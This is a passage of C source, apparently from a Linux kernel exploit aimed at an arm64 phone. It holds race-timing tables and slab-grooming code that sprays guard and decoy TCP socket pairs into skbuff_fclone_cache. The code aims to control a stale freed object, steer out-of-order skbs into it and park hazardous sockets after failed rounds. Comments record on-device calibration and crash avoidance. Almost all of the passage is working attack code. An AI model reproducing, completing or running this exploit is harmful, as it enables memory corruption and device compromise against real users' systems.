		"QUARANTINE success=%u reason=%s; hazardous descriptors retained\n",
		success ? 1U : 0U, reason);
	fflush(stdout);
	fflush(stderr);
#ifndef PHONE_SAFE
	sync();
	reboot(RB_POWER_OFF);
#endif
	/* Automatic fail-safe stop: once every still-open socket in this
	 * process has been handed to the detached keepers, exiting main
	 * cannot run a destructor for a hazardous socket, and the App route
	 * observes a non-zero exit instead of waiting for its timeout.  If
	 * any handoff failed (or keepers are unavailable), keep the process
	 * parked so no fd is dropped locally. */
	if (!success && keeper_available()) {
		release_safe_pools();
		if (keeper_hold_all_sockets() == 0 &&
		    g_keeper_hold_failures == 0U) {
			fprintf(stderr, "FAILSTOP reason=%s rc=3\n", reason);
			fflush(stdout);
			fflush(stderr);
			_exit(3);
		}
		fprintf(stderr,
			"FAILSTOP_UNAVAILABLE reason=%s hold_failures=%u; parking\n",
			reason, g_keeper_hold_failures);
		fflush(stderr);
	}
	for (;;)
		pause();
}


#define FULL_LEAK_MAX_STAGES 16U
#define FULL_FINAL_MAX_STAGES 24U
#define FULL_GATE_ATTEMPTS_PER_STAGE 4U
#define FULL_GUARD_COUNT 1648U
#define FULL_PRE_GUARD_COUNT 1008U
/* Clean-fill guards armed on q_cpu immediately before the race.  The
 * skbuff_fclone_cache is shared with every TCP skb on the device, and
 * quarantined failed rounds retain live V/L skbs in some of its partial
 * slabs.  Allocating well over the cache's free-object count on q_cpu right
 * before each race attempt guarantees the active slab at race time is
 * a fresh slab containing only our guard skbs, not a leftover partial
 * slab poisoned by retained skbs from earlier attempts.  Those guards
 * are drained before Q is closed, so the stale node's slab becomes
 * fully owned by post-gate guards and can be discarded to buddy. */
#define FULL_FLUSH_GUARD_COUNT 2048U
#define FULL_FLUSH_GUARD_MAX   4096U
#define FULL_FIRST_DRAIN_COUNT 448U
#define FULL_RECLAIM_CPU_COUNT 4U
#define FULL_RECLAIM_GUARDS_PER_CPU 140U
#define FULL_REMOTE_KICK_GUARDS_PER_CPU 65U
#define FULL_LOCAL_TAIL_GUARDS_PER_CPU 75U
#define FULL_DEFER_SETTLE_US 1000U
#define FULL_GUARD_BITMAP_WORDS (((FULL_FLUSH_GUARD_MAX > FULL_GUARD_COUNT ? \
	FULL_FLUSH_GUARD_MAX : FULL_GUARD_COUNT) + 63U) / 64U)
#ifndef FULL_LEAK_LOST_SIZE
#define FULL_LEAK_LOST_SIZE 80U
#endif
#ifndef FULL_LEAK_AUX_B_SIZE
#define FULL_LEAK_AUX_B_SIZE OOO_LEN
#endif
#define FULL_LEAK_PIPE_COUNT 256U
#define FULL_LEAK_PIPE_SIZE 262144U
#define FULL_LEAK_PIPE_SHRINK_SIZE 4096U
#define FULL_LEAK_MIN_RESIZED_PIPES 16U
#define FULL_LEAK_RETIRED_PIPE_SIZE 16384

/* 6.18.21 (arm64): calibrated working delay is 300 us; env DELAY_US
 * overrides every stage for on-device tuning. */
static unsigned int full_leak_delay_us[FULL_LEAK_MAX_STAGES] = {
	50U, 75U, 100U, 125U, 150U, 175U, 200U, 250U,
	300U, 150U, 100U, 200U, 300U, 250U, 125U, 75U
};


#define DECOY_MAX_PAIRS 8192U
#define DECOY_MAX_CPUS 16U
/* The guard-drain phase can leave thousands of free objects in
 * skbuff_fclone_cache spread over the per-CPU caches/partial lists,
 * especially after several failed race attempts kept hazardous sockets
 * alive in slabs of their own.  Allocate enough valid one-node OOO decoy
 * skbs to consume all of them: if the kmalloc-512 spray (or the Stage A B
 * send) missed the stale fclone slot, a decoy B skb_s2 then occupies it as
 * a valid one-node rbtree root instead of a freed SLUB object whose
 * rbnode.parent_color holds the coded freelist pointer.
 *
 * Allocation notes (validated with tmp/probe_decoy_v7.c):
 *  - A zero-window design that queued L during prepare and B at fire
 *    time coalesces B into the already-queued L skb; the split then
 *    happens on the CPU that opens the window, and draining dummy fill
 *    bytes frees fclone objects into that CPU's freelist first, so the
 *    decoy allocations only recycle those objects and never reach the
 *    stale slot.  Instead decoy pairs stay idle (window fully open) and
 *    decoy_fire sends L then B on the target CPU: the L skb is allocated
 *    on that CPU, TCP splits/delivers there, and B arrives as an OOO
 *    node carried by an fclone object allocated on the same CPU.
 *  - An out-of-order L/B split needs L to be a whole multiple of the
 *    sender MSS so that the B segment is not merged into an L segment
 *    (which the socket filter would drop).  The listener advertises a
 *    small MSS (TCP_MAXSEG) so several L segments plus B still fit in
 *    the initial congestion window: each segment's L skb (and the split
 *    fragments) allocates fresh fclone objects on the pinned CPU.
 *  - decoy_fire_b concentrates most B allocations on the stale object's
 *    CPU (q_cpu).  Spreading 1536 allocations as 192/CPU did not cover
 *    the per-CPU partial lists left behind by failed attempts, and a
 *    stale slot in a still-cached partial slab then panicked in rb_next.
 *  - Decoy sockets bind their local ports from a dedicated range
 *    (10000..19999) instead of ephemeral ports (32768..60999): race
 *    victim/q ports with PORT_SHIFT >= 9000 live in the ephemeral range,
 *    so decoy sockets used to collide with race port binds, and a shared
 *    listener keeps total port usage at count+1. */
#define DECOY_PER_CPU_DEFAULT 192U
#define DECOY_PAIRS_DEFAULT 8192U
#define DECOY_PORT_BASE 4000U
#define DECOY_PORT_END 19999U
#define DECOY_RCVBUF 2048
#define DECOY_MSS 512
#define DECOY_MAX_SEGMENTS 9U

static cpu_set_t g_decoy_allowed_cpus;
static bool g_decoy_allowed_cpus_valid;

static bool decoy_enabled(void)
{
	const char *e = getenv("DECOY");

	return e == NULL || e[0] == '\0' || atoi(e) != 0;
}

/* Decoy receivers only need to drop the gap-creating 'L' segment and
 * accept the trailing 'B' segment.  The race's 4000-insn hot filter is
 * not needed here and would only slow the decoy phases down.  Socket
 * filters see skb->data at the TCP header; offset 40 is inside the
 * payload for both L (single MSS) and B (64 bytes) since the TCP header
 * is at most 32 bytes with timestamps. */
static int decoy_attach_drop_l(int descriptor)
{
	struct sock_filter insns[] = {
		BPF_STMT(BPF_LD | BPF_B | BPF_ABS, 40),
		BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, 'L', 0, 1),
		BPF_STMT(BPF_RET | BPF_K, 0),
		BPF_STMT(BPF_RET | BPF_K, 0xffffffff),
	};
	struct sock_fprog program = {
		.len = (unsigned short)(sizeof(insns) / sizeof(insns[0])),
		.filter = insns,
	};

	return setsockopt(descriptor, SOL_SOCKET, SO_ATTACH_FILTER,
			  &program, sizeof(program));
}

static void decoy_capture_allowed_cpus(void)
{
	CPU_ZERO(&g_decoy_allowed_cpus);
	g_decoy_allowed_cpus_valid =
		sched_getaffinity(0, sizeof(g_decoy_allowed_cpus),
				  &g_decoy_allowed_cpus) == 0;
}

/* When the probe found only a subset of CPUs actually enforce affinity,
 * keep decoy preparation and B-sweep coverage on those strict CPUs. */
static void pin_filter_decoy_cpus_to_strict(void)
{
	int cpu;
	unsigned int kept = 0;

	if (!g_pin_strict_valid || g_pin_strict_mask == 0 ||
	    !g_decoy_allowed_cpus_valid)
		return;
	for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
		if (!CPU_ISSET(cpu, &g_decoy_allowed_cpus))
			continue;
		if (cpu < 64 && (g_pin_strict_mask & (UINT64_C(1) << cpu)))
			kept++;
		else
			CPU_CLR(cpu, &g_decoy_allowed_cpus);
	}
	if (kept == 0)
		g_decoy_allowed_cpus_valid = false;
}

/* Return the process-wide allowed CPU list minus @avoid_cpu.  Callers
 * are frequently pinned to q_cpu while spawning parallel helper threads;
 * sched_getaffinity(0) on such a thread returns only q_cpu, which made
 * every worker inherit the pinned mask and silently serialized pair
 * creation on the race CPU.  Use the startup snapshot instead. */
static unsigned int proc_allowed_cpus(int *out, unsigned int cap,
				      int avoid_cpu)
{
	cpu_set_t mask;
	unsigned int n = 0;
	int i;

	CPU_ZERO(&mask);
	if (g_decoy_allowed_cpus_valid) {
		mask = g_decoy_allowed_cpus;
	} else if (sched_getaffinity(0, sizeof(mask), &mask) != 0) {
		return 0;
	}
	for (i = 0; i < CPU_SETSIZE && n < cap; i++) {
		if (CPU_ISSET(i, &mask) && i != avoid_cpu)
			out[n++] = i;
	}
	if (n == 0) {
		for (i = 0; i < CPU_SETSIZE && n < cap; i++) {
			if (CPU_ISSET(i, &mask))
				out[n++] = i;
		}
	}
	return n;
}

struct decoy_set {
	unsigned int count;
	unsigned int sent;
	unsigned int ooo;
	unsigned int err_pairs;
	unsigned int incomplete_count;
	unsigned int per_cpu;
	unsigned int l_len;
	unsigned int mss;
	int ncpu;
	int cpus[DECOY_MAX_CPUS];
	bool incomplete;
	unsigned char *failed;
	struct pair *pairs;
	unsigned int *llens;
	unsigned int *wnds;
};

static void decoy_init(struct decoy_set *d)
{
	memset(d, 0, sizeof(*d));
}

static unsigned int decoy_init_cpus(struct decoy_set *d)
{
	int c;

	d->ncpu = 0;
	if (g_decoy_allowed_cpus_valid) {
		for (c = 0; c < CPU_SETSIZE &&
			    d->ncpu < (int)DECOY_MAX_CPUS; c++) {
			if (CPU_ISSET(c, &g_decoy_allowed_cpus))
				d->cpus[d->ncpu++] = c;
		}
	}
	if (d->ncpu == 0) {
		cpu_set_t allowed;

		CPU_ZERO(&allowed);
		if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0) {
			for (c = 0; c < 8 &&
				    d->ncpu < (int)DECOY_MAX_CPUS; c++)
				d->cpus[d->ncpu++] = c;
			return (unsigned int)d->ncpu;
		}
		for (c = 0; c < CPU_SETSIZE &&
			    d->ncpu < (int)DECOY_MAX_CPUS; c++) {
			if (CPU_ISSET(c, &allowed))
				d->cpus[d->ncpu++] = c;
		}
	}
	return (unsigned int)d->ncpu;
}

static int decoy_pick_cpu(int old_cpu, int morph_cpu, int v_cpu, int q_cpu)
{
	int c;

	for (c = 0; c < 8; c++) {
		cpu_set_t set;

		if (c == old_cpu || c == morph_cpu || c == v_cpu || c == q_cpu)
			continue;
		CPU_ZERO(&set);
		CPU_SET(c, &set);
		if (sched_setaffinity(0, sizeof(set), &set) == 0)
			return c;
	}
	return q_cpu;
}

/* Decoy sockets bind local ports from a dedicated non-ephemeral range so
 * they never collide with race ports (20000+PORT_SHIFT, which overlap the
 * kernel ephemeral range 32768..60999 when PORT_SHIFT >= 9000). */
struct decoy_port_cursor {
	atomic_uint next;
	uint32_t addr;
};

static atomic_uint g_decoy_alias_seq;

static uint32_t decoy_alias_addr(unsigned int alias_seq)
{
	unsigned int seed =
		((unsigned int)getpid() * 1103515245U) ^
		(unsigned int)(monotonic_ns() >> 20) ^
		(alias_seq * 2654435761U);

	return htonl(0x7f000000U | (2U + (seed % 249U)));
}

static int decoy_bind_port(int fd, struct decoy_port_cursor *cursor,
			   uint16_t *port_out)
{
	struct sockaddr_in local;
	unsigned int tries = DECOY_PORT_END - DECOY_PORT_BASE + 1U;

	{
		const unsigned int span = DECOY_PORT_END - DECOY_PORT_BASE + 1U;

		while (tries--) {
			unsigned int raw = atomic_fetch_add_explicit(
				&cursor->next, 1U, memory_order_relaxed);
			uint16_t port = (uint16_t)(DECOY_PORT_BASE +
				((raw - DECOY_PORT_BASE) % span));

			memset(&local, 0, sizeof(local));
			local.sin_family = AF_INET;
			local.sin_addr.s_addr = cursor->addr;
			local.sin_port = htons(port);
			if (bind(fd, (struct sockaddr *)&local,
				 sizeof(local)) == 0) {
				*port_out = port;
				return 0;
			}
			if (errno != EADDRINUSE && errno != EACCES &&
			    errno != EPERM)
				return -errno;
		}
	}
	return -EADDRINUSE;
}

/* One shared listener carries every decoy connection: each pair only
 * consumes one sender-side port from the dedicated range, so a 6144-pair
 * pool needs 6145 ports instead of 12288 and does not exhaust the
 * ephemeral range across retries. */
static int decoy_open_listener(struct sockaddr_in *address_out,
			       struct decoy_port_cursor *cursor)
{
	struct sockaddr_in address;
	socklen_t address_length = sizeof(address);
	uint16_t port;
	int listener;
	int error_number = 0;
	int rcvbuf = DECOY_RCVBUF;

	listener = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC,
			  0);
	if (listener < 0)
		return -errno;
	if (set_integer_option(listener, SOL_SOCKET, SO_REUSEADDR, 1) != 0 ||
	    set_integer_option(listener, SOL_SOCKET, SO_RCVBUF, rcvbuf) != 0 ||
	    set_integer_option(listener, IPPROTO_TCP, TCP_MAXSEG,
			       DECOY_MSS) != 0) {
		error_number = errno;
		goto failure;
	}
	error_number = decoy_bind_port(listener, cursor, &port);
	if (error_number != 0)
		goto failure;
	if (listen(listener, 128) != 0 ||
	    getsockname(listener, (struct sockaddr *)&address,
			&address_length) != 0) {
		error_number = errno;
		goto failure;
	}
	address.sin_family = AF_INET;
	address.sin_addr.s_addr = cursor->addr;
	*address_out = address;
	return listener;

failure:
	close(listener);
	return error_number != 0 ? error_number : EINVAL;
}

/* Establish one idle decoy connection on the shared listener with a small
 * MSS and attach the drop-L filter.  Compute the per-pair L length so
 * that L consists of whole MSS-sized segments and B stays a separate final
 * segment within both the peer receive window and the sender's initial
 * congestion window. */
static int decoy_make_pair(const struct sock_filter *filter,
			   int listener, const struct sockaddr_in *address,
			   struct decoy_port_cursor *cursor,
			   struct pair *pair, unsigned int *l_len_out,
			   unsigned int *mss_out, unsigned int *wnd_out)
{
	struct tcp_info info;
	socklen_t info_size = sizeof(info);
	uint16_t local_port;
	int accepted;
	int error_number = 0;
	unsigned int max_win_seg, max_cwnd_seg, nseg;

	(void)filter;
	pair->tx = -1;
	pair->rx = -1;
	pair->tx = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC,
			  0);
	if (pair->tx < 0)
		return -errno;
	if (set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	error_number = decoy_bind_port(pair->tx, cursor, &local_port);
	if (error_number != 0)
		goto failure_pair;
	error_number = connect_until(pair->tx,
				     (const struct sockaddr *)address,
				     sizeof(*address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure_pair;
	accepted = accept_until(listener, deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (accepted < 0) {
		error_number = -accepted;
		goto failure_pair;
	}
	pair->rx = accepted;
	if (set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	error_number = decoy_attach_drop_l(pair->rx);
	if (error_number != 0)
		goto failure_pair;
	memset(&info, 0, sizeof(info));
	if (getsockopt(pair->tx, IPPROTO_TCP, TCP_INFO, &info,
		       &info_size) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	if (info.tcpi_snd_mss < 128U || info.tcpi_snd_mss > 2040U ||
	    info.tcpi_snd_wnd < info.tcpi_snd_mss + OOO_LEN ||
	    info.tcpi_snd_cwnd < 2U) {
		fprintf(stderr,
			"DECOY_PAIR_BAD_GEOM wnd=%u mss=%u cwnd=%u\n",
			info.tcpi_snd_wnd, info.tcpi_snd_mss,
			info.tcpi_snd_cwnd);
		error_number = EINVAL;
		goto failure_pair;
	}
	/* A single MSS-sized L segment creates the out-of-order gap for
	 * the following B segment; keeping L short keeps the L->B phase
	 * short and leaves the retransmit timer far from expiry. */
	max_win_seg = (info.tcpi_snd_wnd - OOO_LEN) / info.tcpi_snd_mss;
	max_cwnd_seg = (unsigned int)info.tcpi_snd_cwnd - 1U;
	nseg = max_win_seg < max_cwnd_seg ? max_win_seg : max_cwnd_seg;
	if (nseg > 1U)
		nseg = 1U;
	if (nseg == 0U) {
		error_number = EINVAL;
		goto failure_pair;
	}
	*l_len_out = nseg * info.tcpi_snd_mss;
	if (mss_out != NULL)
		*mss_out = info.tcpi_snd_mss;
	if (wnd_out != NULL)
		*wnd_out = info.tcpi_snd_wnd;
	return 0;

failure_pair:
	if (pair->rx >= 0)
		close(pair->rx);
	if (pair->tx >= 0)
		close(pair->tx);
	pair->rx = -1;
	pair->tx = -1;
	return error_number != 0 ? error_number : EINVAL;
}

static void decoy_free_arrays(struct decoy_set *d)
{
	free(d->pairs);
	free(d->failed);
	free(d->llens);
	free(d->wnds);
	d->pairs = NULL;
	d->failed = NULL;
	d->llens = NULL;
	d->wnds = NULL;
}

#define DECOY_PREPARE_THREADS 16U

struct decoy_prepare_worker_ctx {
	struct decoy_set *d;
	const struct sock_filter *filter;
	struct decoy_port_cursor *cursor;
	unsigned int want;
	unsigned int *mss;
	unsigned int *wnds;
	atomic_uint next_index;
	atomic_uint failures;
	int worker_cpu[DECOY_MAX_CPUS];
	unsigned int worker_ncpu;
};

struct decoy_prepare_worker_arg {
	struct decoy_prepare_worker_ctx *ctx;
	int listener;
	struct sockaddr_in address;
	unsigned int tid;
};

static void *decoy_prepare_worker(void *opaque)
{
	struct decoy_prepare_worker_arg *arg = opaque;
	struct decoy_prepare_worker_ctx *ctx = arg->ctx;
	int cpu = ctx->worker_cpu[arg->tid % ctx->worker_ncpu];

	if (cpu >= 0) {
		cpu_set_t set;

		CPU_ZERO(&set);
		CPU_SET(cpu, &set);
		(void)sched_setaffinity(0, sizeof(set), &set);
	}
	for (;;) {
		unsigned int idx = atomic_fetch_add_explicit(
			&ctx->next_index, 1U, memory_order_relaxed);
		unsigned int l_len = 0, mss = 0, wnd = 0;
		int err;

		if (idx >= ctx->want)
			break;
		err = decoy_make_pair(ctx->filter, arg->listener,
				      &arg->address, ctx->cursor,
				      &ctx->d->pairs[idx], &l_len, &mss,
				      &wnd);
		if (err != 0) {
			unsigned int f = atomic_fetch_add_explicit(&ctx->failures, 1U,
							   memory_order_relaxed);
			if (f < 6U)
				fprintf(stderr, "DECOY_ERR idx=%u err=%d\n",
					idx, err);
			ctx->d->failed[idx] = 1;
			continue;
		}
		ctx->d->llens[idx] = l_len;
		ctx->mss[idx] = mss;
		ctx->wnds[idx] = wnd;
		ctx->d->failed[idx] = 0;
	}
	return NULL;
}

static unsigned int decoy_prepare(struct decoy_set *d,
				  const struct sock_filter *filter,
				  int avoid_cpu)
{
	unsigned int per_cpu = DECOY_PER_CPU_DEFAULT;
	unsigned int want = DECOY_PAIRS_DEFAULT;
	unsigned int i;
	unsigned int min_mss = 0;
	unsigned int alias_seq;
	unsigned int nthreads;
	unsigned int created = 0;
	unsigned int failed = 0;
	unsigned int kept = 0;
	unsigned int *mss = NULL;
	struct decoy_port_cursor cursor;
	struct decoy_prepare_worker_ctx ctx;
	struct decoy_prepare_worker_arg args[DECOY_PREPARE_THREADS];
	pthread_t threads[DECOY_PREPARE_THREADS];
	int listeners[DECOY_PREPARE_THREADS];
	struct sockaddr_in addresses[DECOY_PREPARE_THREADS];

	/* A parked decoy pool from an earlier safe miss keeps its loopback
	 * ports bound in the keeper for the lifetime of the boot.  Rotate
	 * through 127.0.0.2..127.0.0.250 (deterministic per pid/process and
	 * slot) so a subsequent run can allocate its full 6144-pair pool
	 * without a reboot; decoy counts, CPU focus and ordering are
	 * unchanged. */
	alias_seq = atomic_fetch_add_explicit(&g_decoy_alias_seq, 1U,
					      memory_order_relaxed);
	memset(&cursor, 0, sizeof(cursor));
	atomic_init(&cursor.next, DECOY_PORT_BASE);
	cursor.addr = decoy_alias_addr(alias_seq);

	decoy_init(d);
	decoy_init_cpus(d);
	if (d->ncpu <= 0)
		return 0;
	{
		const char *e = getenv("DECOY_PAIRS");

		if (e != NULL && e[0] != '\0') {
			unsigned long v = strtoul(e, NULL, 0);

			if (v >= 1UL && v <= DECOY_MAX_PAIRS)
				want = (unsigned int)v;
		}
	}
	{
		const char *e = getenv("DECOY_PER_CPU");

		if (e != NULL && e[0] != '\0') {
			unsigned long v = strtoul(e, NULL, 0);

			if (v >= 1UL && v <= 1024UL) {
				per_cpu = (unsigned int)v;
				want = per_cpu * (unsigned int)d->ncpu;
			}
		}
	}
	if (want > DECOY_MAX_PAIRS)
		want = DECOY_MAX_PAIRS;
	if (want == 0)
		return 0;
	per_cpu = (want + (unsigned int)d->ncpu - 1U) /
		(unsigned int)d->ncpu;
	d->per_cpu = per_cpu;
	d->pairs = calloc(want, sizeof(*d->pairs));
	d->failed = calloc(want, 1);
	d->llens = calloc(want, sizeof(*d->llens));
	d->wnds = calloc(want, sizeof(*d->wnds));
	mss = calloc(want, sizeof(*mss));
	if (d->pairs == NULL || d->failed == NULL || d->llens == NULL ||
	    d->wnds == NULL || mss == NULL) {
		free(mss);
		decoy_free_arrays(d);
		return 0;
	}
	for (i = 0; i < want; i++) {
		d->pairs[i].tx = d->pairs[i].rx = -1;
		/* Mark every slot failed until a worker actually establishes
		 * its pair, so slots whose worker thread could not be created
		 * are never compacted in as live pairs. */
		d->failed[i] = 1;
	}

	memset(&ctx, 0, sizeof(ctx));
	ctx.d = d;
	ctx.filter = filter;
	ctx.cursor = &cursor;
	ctx.want = want;
	ctx.mss = mss;
	ctx.wnds = d->wnds;
	atomic_init(&ctx.next_index, 0);
	atomic_init(&ctx.failures, 0);
	for (i = 0; i < (unsigned int)d->ncpu; i++) {
		if (d->cpus[i] == avoid_cpu)
			continue;
		ctx.worker_cpu[ctx.worker_ncpu++] = d->cpus[i];
	}
	if (ctx.worker_ncpu == 0) {
		for (i = 0; i < (unsigned int)d->ncpu; i++)
			ctx.worker_cpu[ctx.worker_ncpu++] = d->cpus[i];
	}
	nthreads = want < DECOY_PREPARE_THREADS ? want :
		   DECOY_PREPARE_THREADS;
	if (nthreads == 0)
		nthreads = 1;

	/* One listener per worker keeps each pair's tx/rx strictly matched
	 * while still sharing the atomic port cursor. */
	for (i = 0; i < nthreads; i++) {
		listeners[i] = decoy_open_listener(&addresses[i], &cursor);
		if (listeners[i] < 0) {
			fprintf(stderr, "DECOY_LISTENER_FAIL errno=%d\n",
				-listeners[i]);
			for (unsigned int j = 0; j < i; j++)
				close(listeners[j]);
			free(mss);
			decoy_free_arrays(d);
			return 0;
		}
	}
	for (i = 0; i < nthreads; i++) {
		args[i].ctx = &ctx;
		args[i].listener = listeners[i];
		args[i].address = addresses[i];
		args[i].tid = i;
		threads[i] = 0;
		if (pthread_create(&threads[i], NULL, decoy_prepare_worker,
				   &args[i]) == 0)
			created++;
		else
			threads[i] = 0;
	}
	if (created == 0) {
		args[0].ctx = &ctx;
		args[0].listener = listeners[0];
		args[0].address = addresses[0];
		args[0].tid = 0;
		decoy_prepare_worker(&args[0]);
	} else {
		for (i = 0; i < nthreads; i++)
			if (threads[i] != 0)
				(void)pthread_join(threads[i], NULL);
	}
	for (i = 0; i < nthreads; i++)
		close(listeners[i]);

	failed = atomic_load_explicit(&ctx.failures, memory_order_relaxed);
	for (i = 0; i < want; i++) {
		if (d->failed[i]) {
			continue;
		}
		if (kept != i) {
			d->pairs[kept] = d->pairs[i];
			d->llens[kept] = d->llens[i];
			d->wnds[kept] = d->wnds[i];
			d->failed[kept] = 0;
		}
		if (d->l_len == 0)
			d->l_len = d->llens[kept];
		if (min_mss == 0 || mss[i] < min_mss)
			min_mss = mss[i];
		kept++;
	}
	d->count = kept;
	d->mss = min_mss;
	free(mss);
	if (failed != 0)
		fprintf(stderr, "DECOY_PREPARE_FAILED failed=%u kept=%u\n",
			failed, kept);
	if (d->count == 0) {
		decoy_free_arrays(d);
		return 0;
	}
	fprintf(stderr,
		"DECOY_GEOM pairs=%u cpus=%d mss=%u l_len=%u ports=%u-%u\n",
		d->count, d->ncpu, d->mss, d->l_len, DECOY_PORT_BASE,
		DECOY_PORT_END);
	return d->count;
}

#define DECOY_CHUNK_PAIRS 64U

static unsigned int decoy_wait_ooo(struct decoy_set *d);

static unsigned int decoy_wait_ooo(struct decoy_set *d)
{
	unsigned int i, j;

	/* Wait until every non-failed receiver reports its B skb queued in
	 * the OOO rbtree. */
	{
		uint64_t deadline = deadline_after_ms(5000U);

		for (j = 0;; j++) {
			unsigned int complete = 0;
			unsigned int total = 0;
			unsigned int failed = 0;

			for (i = 0; i < d->count; i++) {
				unsigned int n = 0;

				if (d->failed != NULL && d->failed[i]) {
					failed++;
					continue;
				}
				if (read_ooo_packets(d->pairs[i].rx, &n) ==
				    0) {
					total += n;
					if (n >= 1)
						complete++;
				}
			}
			d->ooo = total;
			d->err_pairs = failed;
			if (complete + failed >= d->count) {
				d->incomplete_count = d->count - complete -
					failed;
				d->incomplete = (d->incomplete_count != 0);
				if (failed != 0)
					d->incomplete = true;
				break;
			}
			if (monotonic_ns() >= deadline || stopping()) {
				unsigned int complete2 = 0;
				unsigned int failed2 = 0;

				for (i = 0; i < d->count; i++) {
					unsigned int n = 0;

					if (d->failed != NULL &&
					    d->failed[i]) {
						failed2++;
						continue;
					}
					if (read_ooo_packets(
						    d->pairs[i].rx, &n) == 0 &&
					    n >= 1)
						complete2++;
				}
				d->incomplete_count = d->count - complete2 -
					failed2;
				if (failed2 != 0)
					d->incomplete = true;
				if (d->incomplete_count != 0)
					d->incomplete = true;
				break;
			}
			usleep(500);
		}
	}
	if (d->incomplete && getenv("DECOY_DEBUG") != NULL) {
		unsigned int shown = 0;

		for (i = 0; i < d->count && shown < 8U; i++) {
			struct tcp_info rxi, txi;
			socklen_t rl = sizeof(rxi), tl = sizeof(txi);
			unsigned int n = 0, rmem = 0, bl = 0;
			int fion = 0;

			if (d->failed != NULL && d->failed[i])
				continue;
			if (read_ooo_packets(d->pairs[i].rx, &n) != 0 || n != 0)
				continue;
			memset(&rxi, 0, sizeof(rxi));
			memset(&txi, 0, sizeof(txi));
			(void)getsockopt(d->pairs[i].rx, IPPROTO_TCP, TCP_INFO,
					 &rxi, &rl);
			(void)getsockopt(d->pairs[i].tx, IPPROTO_TCP, TCP_INFO,
					 &txi, &tl);
			(void)ioctl(d->pairs[i].rx, FIONREAD, &fion);
			(void)read_socket_meminfo(d->pairs[i].rx, &rmem, &bl);
			fprintf(stderr,
				"DECOY_MISS i=%u rx_state=%u rx_ooo=%u rx_rmem=%u rx_bl=%u rx_fion=%d tx_state=%u tx_unacked=%u tx_retrans=%u tx_wnd=%u notsent=%u cwnd=%u ssthresh=%u mss=%u\n",
				i, rxi.tcpi_state, n, rmem, bl, fion,
				txi.tcpi_state, txi.tcpi_unacked,
				txi.tcpi_total_retrans, txi.tcpi_snd_wnd,
				txi.tcpi_notsent_bytes, txi.tcpi_snd_cwnd,
				txi.tcpi_snd_ssthresh, txi.tcpi_snd_mss);
			shown++;
		}
	}
	return d->sent;
}

/* Window-hold decoy arm for Stage B/C.
 *
 * L's fclone object must be allocated while the stale slot is still
 * occupied by post-gate guards, i.e. before the guard drain.  Sending L
 * early normally lets the 200 ms RTO collapse cwnd to 1 before the later
 * B send; holding L with TCP_CORK alone is not enough because the TCP
 * zero-window probe timer flushes a corked partial segment after ~200 ms.
 * To keep L unsent and RTO-free for the whole guard phase, each receiver
 * is first filled to a zero advertised window with in-order 'D' filler
 * (SO_RCVBUF=2048; one 2000-byte send fills it), then L (one byte short
 * of MSS) is queued with TCP_CORK.  With snd_wnd=0 the probe timer only
 * emits zero-window probes and never advances L or starts its RTO.
 *
 * decoy_fire_b() drains the filler to reopen the window, waits for
 * the window update, and then uncorks L and sends B back-to-back on the
 * focus CPU.
 */
/* Arm phase 1: push the full measured receive window of in-order 'D'
 * filler on every decoy pair, pinned to CPUs other than q_cpu.  Sending
 * exactly the advertised window in one call lets the receiver close its
 * window without leaving unsent D bytes ahead of L; decoy_arm_l_wait()
 * verifies that state (and tops up only if the advertised window moved)
 * before queuing L. */
static unsigned int decoy_arm_l_send(struct decoy_set *d, int exclude_cpu)
{
	unsigned char *fill = NULL;
	unsigned int max_wnd = 0;
	unsigned int k, i;
	unsigned int allowed[DECOY_MAX_CPUS];
	unsigned int nallowed = 0;
	int orig_cpu;
	unsigned int armed = 0;

	if (d == NULL || d->pairs == NULL || d->llens == NULL ||
	    d->wnds == NULL || d->count == 0 || d->ncpu <= 0)
		return 0;
	for (i = 0; i < d->count; i++) {
		if (d->failed != NULL && d->failed[i])
			continue;
		if (d->wnds[i] > max_wnd)
			max_wnd = d->wnds[i];
	}
	if (max_wnd == 0U)
		return 0;
	fill = malloc(max_wnd);
	if (fill == NULL)
		return 0;
	memset(fill, 'D', max_wnd);
	for (k = 0; k < (unsigned int)d->ncpu; k++)
		if (d->cpus[k] != exclude_cpu)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	if (nallowed == 0)
		for (k = 0; k < (unsigned int)d->ncpu; k++)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	orig_cpu = sched_getcpu();
	for (k = 0; k < nallowed; k++) {
		if (pin_current_thread((int)allowed[k]) != 0) {
			for (i = k; i < d->count; i += nallowed)
				if (d->failed != NULL)
					d->failed[i] = 1;
			continue;
		}
		for (i = k; i < d->count; i += nallowed) {
			if (d->failed != NULL && d->failed[i])
				continue;
			if (d->wnds[i] == 0U ||
			    send_once(d->pairs[i].tx, fill,
				      (size_t)d->wnds[i]) != 0) {
				if (d->failed != NULL)
					d->failed[i] = 1;
				continue;
			}
			armed++;
		}
	}
	free(fill);
	if (orig_cpu >= 0)
		(void)pin_current_thread(orig_cpu);
	d->sent = armed;
	return armed;
}

/* Arm phase 2: wait until every pair has an exact zero advertised window
 * with all D bytes ACKed, then set TCP_CORK and queue the sub-MSS L
 * segment while pinned off q_cpu.  If the advertised window moved after
 * the initial full-window send, top up only by what the sender is
 * allowed to send now and let it drain before checking again.  Any pair
 * whose window never closes, or has unsent D at a zero window, is marked
 * failed and fails the whole arm closed (caller parks/quarantines). */
static unsigned int decoy_arm_l_wait(struct decoy_set *d, int exclude_cpu)
{
	unsigned char *fill = NULL;
	unsigned char *lost = NULL;
	unsigned char *done = NULL;
	unsigned int max_l = 0;
	unsigned int k, i;
	unsigned int allowed[DECOY_MAX_CPUS];
	unsigned int nallowed = 0;
	unsigned int timeout_count = 0;
	unsigned int bad_state = 0;
	unsigned int remaining;
	int orig_cpu;
	int arm_cpu = -1;
	uint64_t deadline;
	unsigned int armed = 0;

